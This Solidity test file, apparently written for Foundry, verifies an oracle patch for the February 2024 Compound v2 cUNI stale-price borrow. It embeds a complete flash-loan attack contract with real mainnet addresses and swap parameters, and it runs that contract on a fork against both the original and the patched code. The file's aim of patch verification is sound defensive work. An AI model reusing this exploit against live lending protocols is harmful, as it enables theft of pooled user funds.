// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Compound v2 cUNI stale-price borrow (Feb 23, 2024).
//
// The fix is in UniswapAnchoredView.validate(): the UNI price Chainlink reports is stored
// as posted, with no Uniswap TWAP anchor check (patch/src/contracts/Uniswap/
// UniswapAnchoredView.sol). Compound shipped the same change in Proposal 327 by replacing
// the anchored view with an oracle that reads Chainlink directly.
//
// The fix acts on the reporter's price posts, which happen BEFORE the attack. In the
// blocks before the fork block (19,290,920) UNI jumped from $8.34 to $9.71 on Chainlink,
// but the 30-minute TWAP anchor lagged and every post was rejected (PriceGuarded), so the
// stored price stayed at $8.34. The fork state already holds that history. Each test
// therefore replays, on the patched code, the last Chainlink post before the attack
// (round 9227, answer 971300000 = $9.713, posted at block 19,290,919) through the UNI
// reporter (ValidatorProxy 0x70f4...9D90), then runs the unchanged attack:
//   - original code (control): the stored price is the stale $8.34, the attack profits;
//   - patched code: the post is stored, the price is $9.713, the attack cannot repay.
//
// Run offline: _shared/run_poc.sh 2024-02-CompoundUni_exp --match-path test/CompoundUni_patch.sol -vv

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}

interface IBalancerVaultP {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

interface ICTokenP {
    function mint(uint256 mintAmount) external returns (uint256);
    function borrow(uint256 borrowAmount) external returns (uint256);
    function totalBorrows() external view returns (uint256);
    function getCash() external view returns (uint256);
    function borrowBalanceStored(address) external view returns (uint256);
}

interface IComptrollerP {
    function enterMarkets(address[] memory cTokens) external returns (uint256[] memory);
    function getAccountLiquidity(address account) external view returns (uint256, uint256, uint256);
}

interface IUniV3PoolP {
    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes memory data)
        external
        returns (int256 amount0, int256 amount1);
}

interface IUAV {
    function getUnderlyingPrice(address cToken) external view returns (uint256);
    function validate(uint256, int256, uint256, int256 currentAnswer) external returns (bool valid);
}

address constant UAV = 0x50ce56A3239671Ab62f185704Caedf626352741e;
address constant UNI_REPORTER = 0x70f4D236FD678c9DB41a52d28f90E299676d9D90; // Chainlink ValidatorProxy for UNI
address constant VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant CUSDC = 0x39AA39c021dfbaE8faC545936693aC917d5E7563;
address constant COMPTROLLER = 0x3d9819210A31b4961b30EF54bE2aeD79B9c9Cd3B;
address constant CUNI = 0x35A18000230DA775CAc24873d00Ff85BccdeD550;
address constant UNI_WETH_POOL = 0x1d42064Fc4Beb5F8aAF85F4617AE8b3b5B8Bd801;
address constant UNI = 0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984;
address constant WETH_USDC_POOL = 0x88e6A0c2dDD26FEEb64F039a2c41296FcB3f5640;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

/// The attack from test/CompoundUni_exp.sol (ContractTest.testExploit -> receiveFlashLoan
/// -> uniswapV3SwapCallback), moved into its own contract so it can run against both versions.
contract CompoundUniAttacker {
    uint256 public constant AMOUNT = 193_020_254_960;
    uint256 public num = 0;

    function run() external {
        address[] memory tokens = new address[](1);
        uint256[] memory amounts = new uint256[](1);
        tokens[0] = USDC;
        amounts[0] = AMOUNT;
        IBalancerVaultP(VAULT).flashLoan(address(this), tokens, amounts, bytes(""));
    }

    function receiveFlashLoan(address[] memory, uint256[] memory, uint256[] memory, bytes memory) public {
        // pledge the USDC
        IERC20P(USDC).approve(CUSDC, AMOUNT);
        ICTokenP(CUSDC).mint(AMOUNT);
        address[] memory cTokens = new address[](1);
        cTokens[0] = CUSDC;
        IComptrollerP(COMPTROLLER).enterMarkets(cTokens);

        (, uint256 myTotalLiquidity,) = IComptrollerP(COMPTROLLER).getAccountLiquidity(address(this));

        // The max amount of UNI we can borrow = AccountLiquidity / UNI's price in compound
        uint256 max_UNI_borrow = myTotalLiquidity / IUAV(UAV).getUnderlyingPrice(CUNI) * 10 ** IERC20P(UNI).decimals();
        ICTokenP(CUNI).borrow(max_UNI_borrow);

        // Swap: UNI => WETH => USDC
        IUniV3PoolP(UNI_WETH_POOL).swap(
            address(this), true, int256(IERC20P(UNI).balanceOf(address(this))), 42_095_128_740, bytes("")
        );
        IUniV3PoolP(WETH_USDC_POOL).swap(
            address(this),
            false,
            int256(IERC20P(WETH).balanceOf(address(this))),
            1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341,
            bytes("")
        );

        IERC20P(USDC).transfer(msg.sender, AMOUNT); // pay back flashloan
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) public {
        if (num == 0) {
            IERC20P(UNI).transfer(msg.sender, uint256(amount0Delta));
            num++;
        } else {
            IERC20P(WETH).transfer(msg.sender, uint256(amount1Delta));
        }
    }
}

contract CompoundUniPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x50ce56a3239671ab62f185704caedf626352741e.hex";

    // Last Chainlink UNI/USD post before the fork block: round 9227, $9.713 (8 decimals),
    // block 19,290,919 (tx 0x07aa4886...), rejected on-chain with PriceGuarded.
    uint256 constant LAST_ROUND = 9227;
    int256 constant LAST_ANSWER = 971_300_000;
    uint256 constant STALE_PRICE = 8.34e18; // stored UNI price at the fork block (Comptroller format)
    uint256 constant REPORTED_PRICE = 9.713e18; // LAST_ANSWER in Comptroller format

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_290_921 - 1);
        vm.label(UAV, "UniswapAnchoredView");
        vm.label(UNI_REPORTER, "UNI ValidatorProxy");
        vm.label(VAULT, "Balancer vault");
        vm.label(USDC, "USDC");
        vm.label(CUSDC, "cUSDC");
        vm.label(COMPTROLLER, "Comptroller");
        vm.label(CUNI, "cUNI");
        vm.label(UNI, "UNI");
        vm.label(WETH, "WETH");
    }

    function _applyPatch() internal {
        vm.etch(UAV, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The reporter forwards Chainlink's round to the view, as it did on-chain.
    function _replayLastChainlinkPost() internal returns (bool valid) {
        vm.prank(UNI_REPORTER);
        valid = IUAV(UAV).validate(LAST_ROUND - 1, 0, LAST_ROUND, LAST_ANSWER);
    }

    function _deployAttacker() internal returns (CompoundUniAttacker a) {
        a = new CompoundUniAttacker{salt: bytes32(uint256(0xC0FFEE))}();
        vm.label(address(a), "Attacker");
    }

    // ---- control: original code ------------------------------------------------------

    /// The original view already rejected Chainlink's $8.62-$9.71 posts before the fork block
    /// (PriceGuarded, blocks 19,290,889-19,290,919), so the fork state holds the stale $8.34.
    /// (Replaying the post here is not possible offline: the original validate() reads the
    /// Uniswap TWAP observations, which the fork snapshot does not contain.)
    function test_vulnerable_stalePriceAttackProfits() public {
        assertEq(IUAV(UAV).getUnderlyingPrice(CUNI), STALE_PRICE, "stored UNI price at the fork block");

        uint256 cashBefore = ICTokenP(CUNI).getCash();
        CompoundUniAttacker a = _deployAttacker();
        a.run();

        uint256 profit = IERC20P(USDC).balanceOf(address(a));
        uint256 borrowed = ICTokenP(CUNI).borrowBalanceStored(address(a));
        emit log_named_decimal_uint("attacker USDC profit", profit, 6);
        emit log_named_decimal_uint("UNI borrowed", borrowed, 18);
        assertEq(profit, 1_273_306_899, "the stale-price borrow nets 1,273.306899 USDC");
        assertEq(borrowed, 19_788e18, "19,788 UNI borrowed at the stale price");
        assertEq(ICTokenP(CUNI).getCash(), cashBefore - borrowed, "the UNI left the cUNI market");
    }

    // ---- patched code -------------------------------------------------------------------

    function test_patched_exploitBlocked() public {
        _applyPatch();
        assertTrue(_replayLastChainlinkPost(), "patched view stores the $9.713 post");
        assertEq(IUAV(UAV).getUnderlyingPrice(CUNI), REPORTED_PRICE, "UNI priced at Chainlink's $9.713");

        uint256 borrowsBefore = ICTokenP(CUNI).totalBorrows();
        uint256 cashBefore = ICTokenP(CUNI).getCash();
        uint256 vaultUsdcBefore = IERC20P(USDC).balanceOf(VAULT);

        CompoundUniAttacker a = _deployAttacker();
        // At the right price the borrowed UNI sells for less than the flash loan:
        // the repayment transfer fails and the whole transaction reverts.
        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance"));
        a.run();

        assertEq(IERC20P(USDC).balanceOf(address(a)), 0, "attacker keeps no USDC");
        assertEq(ICTokenP(CUNI).totalBorrows(), borrowsBefore, "no UNI borrowed from cUNI");
        assertEq(ICTokenP(CUNI).getCash(), cashBefore, "cUNI keeps its UNI");
        assertEq(IERC20P(USDC).balanceOf(VAULT), vaultUsdcBefore, "Balancer keeps its USDC");
    }

    /// Honest user: the stored price follows Chainlink, borrowing within the limit at that
    /// price works, borrowing the old stale-price limit is refused.
    function test_patched_priceFollowsChainlinkAndBorrowsWork() public {
        _applyPatch();
        assertTrue(_replayLastChainlinkPost());
        assertEq(IUAV(UAV).getUnderlyingPrice(CUNI), REPORTED_PRICE);

        // A later post, also far outside the lagging anchor on-chain ($10.158, block 19,290,921), is stored too.
        vm.prank(UNI_REPORTER);
        assertTrue(IUAV(UAV).validate(LAST_ROUND, LAST_ANSWER, LAST_ROUND + 1, 1_015_869_200));
        assertEq(IUAV(UAV).getUnderlyingPrice(CUNI), 10.158692e18, "next Chainlink post stored");

        address user = makeAddr("honest user");
        uint256 supply = 10_000e6;
        vm.prank(VAULT);
        IERC20P(USDC).transfer(user, supply);

        vm.startPrank(user);
        IERC20P(USDC).approve(CUSDC, supply);
        assertEq(ICTokenP(CUSDC).mint(supply), 0, "mint ok");
        address[] memory cTokens = new address[](1);
        cTokens[0] = CUSDC;
        IComptrollerP(COMPTROLLER).enterMarkets(cTokens);
        (, uint256 liquidity,) = IComptrollerP(COMPTROLLER).getAccountLiquidity(user);
        uint256 price = IUAV(UAV).getUnderlyingPrice(CUNI);

        // the limit the stale $8.34 price would have allowed is now too much
        uint256 tooMuch = liquidity * 1e18 / STALE_PRICE;
        (bool ok, bytes memory ret) = CUNI.call(abi.encodeWithSelector(ICTokenP.borrow.selector, tooMuch));
        assertTrue(!ok || abi.decode(ret, (uint256)) != 0, "stale-price limit refused");
        assertEq(IERC20P(UNI).balanceOf(user), 0);

        // 99% of the limit at the current price is fine
        uint256 fine = liquidity * 1e18 / price * 99 / 100;
        assertEq(ICTokenP(CUNI).borrow(fine), 0, "borrow within the limit works");
        vm.stopPrank();
        assertEq(IERC20P(UNI).balanceOf(user), fine, "user received the UNI");
        emit log_named_decimal_uint("honest borrow (UNI)", fine, 18);
    }
}
